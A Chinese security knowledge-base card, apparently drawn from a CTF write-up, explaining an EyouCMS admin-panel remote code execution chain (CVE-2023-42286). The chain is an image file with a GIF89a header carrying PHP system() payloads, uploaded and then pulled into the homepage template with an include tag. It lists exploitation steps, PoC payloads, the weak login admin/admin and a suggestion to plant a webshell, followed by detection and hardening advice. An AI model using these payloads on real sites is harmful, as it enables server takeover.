---
id: web-php-rce-eyoucms-backend-image-horse-template-include
title: 易优CMS 后台图片马上传 + 模板 include 标签包含执行：GIF89a 头混入 PHP，后台上传后编辑 template/pc/index.htm 引图，前台回显命令结果
type: scenario
domain: web
path: web/php/rce
technique: eyoucms-backend-image-horse-template-include-rce
tags:
- php
- eyoucms
- cms
- file-upload
- file-inclusion
- template-include
- rce
- backend
cve:
- CVE-2023-42286
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1132
  verified_at: '2026-12-13T08:11:36+08:00'
  notes: 已对照原文与图04-12核对；include路径经图09放大确认../uploads/allimg一致；版本v16.4正文与图05 v1.6.3不一致未填versions；未对真实站点执行
url: /docs/web/php/rce/web-php-rce-eyoucms-backend-image-horse-template-include/
draft: false
kb_aliases:
- 易优CMS 图片马 getshell
- eyoucms 模板 include 图片
- 后台接口配置上传图片马
- CVE-2023-42286 利用
- 模板 include 标签包含图片马
---

## 一句话结论

取得易优CMS（EyouCMS）后台管理员权限后，先在后台"接口配置"等图片上传点上传一张以 `GIF89a` 开头、内容为 `<?php system('ls /');?>` 的图片马（扩展名 .jpg，Content-Type 可伪装为 image/jpeg），再进入模板管理编辑 `template/pc/index.htm`，追加 `{eyou:include file="../uploads/allimg/<日期>/<上传文件>.jpg" /}` 模板标签并提交；模板编译/渲染会把上传图片当模板片段包含解析，图片中的 PHP 被引擎执行，访问前台首页即回显命令结果（原文对应 CVE-2023-42286 的公开利用链）。

## 原理

- **图片马绕过上传校验**：上传接口按扩展名/Content-Type 或只看文件头判断图片，`GIF89a<?php system('ls /');?>`、文件名为 `1.jpg`、Content-Type 为 `image/jpeg` 即可通过；文件被以随机名存入 `/uploads/allimg/<日期>/1-<时间戳>.jpg`，响应 JSON 返回可访问路径。
- **模板 include 标签把上传文件纳入模板**：EyouCMS 的模板语法支持 `{eyou:include file="..." /}`（同类还有 `{eyou:static file="..." /}`）；后台模板管理可直接编辑 `template/pc/index.htm` 并保存。把 include 指向刚上传的图片后，模板编译/渲染阶段会把该文件内容当作模板代码并入，`<?php ... ?>` 片段随编译产物执行——这就是"上传图片马"最终变 RCE 的关键。
- **为什么不是普通文件包含**：这里不依赖 PHP 的 `include` 直接包含图片，而是利用 CMS 自身的模板标签/编译器把用户可控文件纳入模板解析；模板目录通常被编译到缓存文件再执行，因此前端页面访问就会触发。
- **后台入口**：原文目标的后台登录在 `/login.php`，用弱口令 `admin/admin` 进入；接口配置（微信公众号配置）提供上传按钮，模板管理提供在线编辑，两者都是管理员功能，安全边界完全落在"后台管理员"这一层。
- **两轮执行**：第一轮图片马执行 `ls /`，在首页回显根目录并发现 `flag.txt`；第二轮改上传 `<?php system("cat /flag.txt");?>` 的图片马，模板中替换 include 路径后访问首页直接读取 flag。
- **成立条件**：模板编辑器不禁止 include 标签、上传目录文件可被模板引擎包含、上传校验只看表面特征、后台弱口令。任一环节收紧都会显著抬高利用门槛。

## 触发条件

- 已取得易优CMS 后台管理员会话（弱口令、默认口令或后台绕过）。
- 后台存在可上传图片素材的功能（如微信公众号接口配置的上传按钮），且上传文件落在站点可访问目录（通常是 `/uploads/allimg/...`）。
- 后台模板管理可编辑前台模板（`template/pc/index.htm`）并保存，模板引擎支持 include 标签且未禁用。
- 站点前台使用被编辑的模板组；PHP 未禁用相关执行能力。

## 利用步骤

1. 登录后台（`/login.php`，原文弱口令 `admin/admin`）。
2. 构造图片马并在后台上传点上传：
   ```text
   GIF89a<?php system('ls /');?>
   ```
   文件名 `1.jpg`，Content-Type `image/jpeg`；上传成功后响应返回 `/uploads/allimg/<日期>/1-<时间戳>.jpg`。
3. 进入模板管理，编辑 `template/pc/index.htm`，在模板合适位置追加：
   ```text
   {eyou:include file="../uploads/allimg/<日期>/1-<时间戳>.jpg" /}
   ```
   提交保存。
4. 访问站点首页，页面回显 `ls /` 的输出（原文可见 Docker 根目录与 `flag.txt`）。
5. 以同样方式上传内容为 `<?php system("cat /flag.txt");?>` 的 `1.gif` 图片马，把模板 include 路径改为新文件，访问首页读取 flag。
6. 需要驻留时可在图片马中写入功能更完整的 webshell 载荷；验证后恢复模板与上传文件。

## PoC

```text
# 1) 图片马（GIF89a 头 + PHP）
GIF89a<?php system('ls /');?>
# 存为 1.jpg，后台上传，记下返回的 /uploads/allimg/<日期>/1-<时间戳>.jpg

# 2) 模板管理编辑 template/pc/index.htm，追加：
{eyou:include file="../uploads/allimg/<日期>/1-<时间戳>.jpg" /}

# 3) 访问首页回显命令输出；再上传 cat /flag.txt 的图片马并替换 include 路径
```

## 变体与关联

- 同产品不同链路：后台模板管理直接写入 `<?=exec('whoami');` 见 [[web-php-rce-eyoucms-backend-template-php-exec-webshell]]；本卡走"图片马上传 + include 标签引用"，不直接改模板代码内容，更依赖上传点与 include 编译链。
- 上传校验绕过族见 [[web-generic-file-upload-eyoucms-uploadify-preview-data-uri-subtype-php]]（uploadify 预览 data URI 子类型）与 web/generic/file-upload 下的图片马/二次渲染等卡。
- 文件包含族见 [[web-php-file-inclusion-eyoucms-weapp-downloadinstall-include-config]] 及 web/php/file-inclusion 目录。
- 模板 include 指向的位置也可换为其他用户可控文件（日志、头像、临时文件），本质是"让模板编译器吃掉上传内容"。

## 检测与防御

- 加固：后台上传目录禁止模板/脚本解析（移出模板可包含范围、随机化路径与后缀、图片二次渲染重编码）；模板编辑器禁用 `{eyou:include}` 指向上传目录或直接移除在线编辑；后台强口令、验证码、登录限源与二次认证。
- 检测：`template/pc/index.htm` 等模板文件出现 `{eyou:include file=` 指向 `/uploads/` 或非模板目录；后台上传后短时间内模板变更并伴随前台异常输出；上传文件内容含 `<?php`/`<?=`/`system` 等特征。
- 响应：恢复模板与上传目录、排查同后台账号的其他上传文件、重置管理员口令。
